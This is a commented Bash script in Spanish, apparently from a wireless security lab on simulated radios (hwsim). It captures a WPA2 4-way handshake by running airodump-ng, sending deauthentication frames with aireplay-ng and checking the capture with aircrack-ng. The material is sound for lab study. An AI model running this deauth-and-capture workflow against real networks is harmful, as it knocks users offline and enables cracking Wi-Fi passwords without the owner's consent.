#!/usr/bin/env bash
# =============================================================================
# 03 - Capturar el 4-way handshake
# MAQUINA : parrot
# ORDEN   : tercero. Requiere 02-ap-up.sh (AP arriba y cliente conectado).
# RESULT  : ~/lab/cap-01.cap con "WPA (1 handshake)"
# =============================================================================
# Leccion aprendida: el deauth debe ocurrir MIENTRAS airodump captura, y el
# archivo se borra ANTES, nunca despues (si borras despues, borras la evidencia).
set -uo pipefail
export PATH="$PATH:/usr/sbin:/sbin"

# Las MAC se leen de la interfaz. En hwsim son fijas:
# ap0 02:00:00:00:00:00 | sta0 02:00:00:00:01:00 | mon0 ...:02:00 | sta1 ...:03:00
AP_MAC=$(cat /sys/class/net/ap0/address)
STA_MAC=$(cat /sys/class/net/sta0/address)
echo "AP=$AP_MAC  STA=$STA_MAC"

# Limpiar capturas anteriores PARA QUE airodump no cree cap-02, cap-03...
# (airodump nunca sobrescribe: incrementa el sufijo, y luego uno revisa el viejo)
rm -f /home/user/lab/cap-*.cap

# El monitor debe estar en el mismo canal que el AP. -c en airodump lo fija,
# pero se deja explicito porque aireplay espera el beacon de ESE canal.
sudo iw dev mon0 set channel 6

# airodump-ng:
#   mon0          interfaz en modo monitor
#   -c 6          canal
#   --bssid       filtra solo nuestro AP (menos ruido)
#   -w prefijo    escribe prefijo-01.cap
#   -o pcap       solo formato pcap (evita csv/kismet innecesarios)
# timeout 45: se cierra solo, asi no hay que sincronizar Ctrl+C
sudo timeout 60 airodump-ng mon0 -c 6 --bssid "$AP_MAC" -w /home/user/lab/cap -o pcap >/tmp/airodump.log 2>&1 &
sleep 8   # dar tiempo a ver beacons y la estacion

# aireplay-ng --deauth: envia 4 tramas de desautenticacion dirigidas.
#   -a AP   -c cliente
# En WPA2 el cliente se reconecta y eso genera un handshake NUEVO.
# "0 ACKs" es normal en radios virtuales: no hay ACK real.
sudo timeout 25 aireplay-ng --deauth 4 -a "$AP_MAC" -c "$STA_MAC" mon0

sleep 20
echo "--- verificacion (esperado: WPA (1 handshake))"
aircrack-ng /home/user/lab/cap-01.cap | tail -5
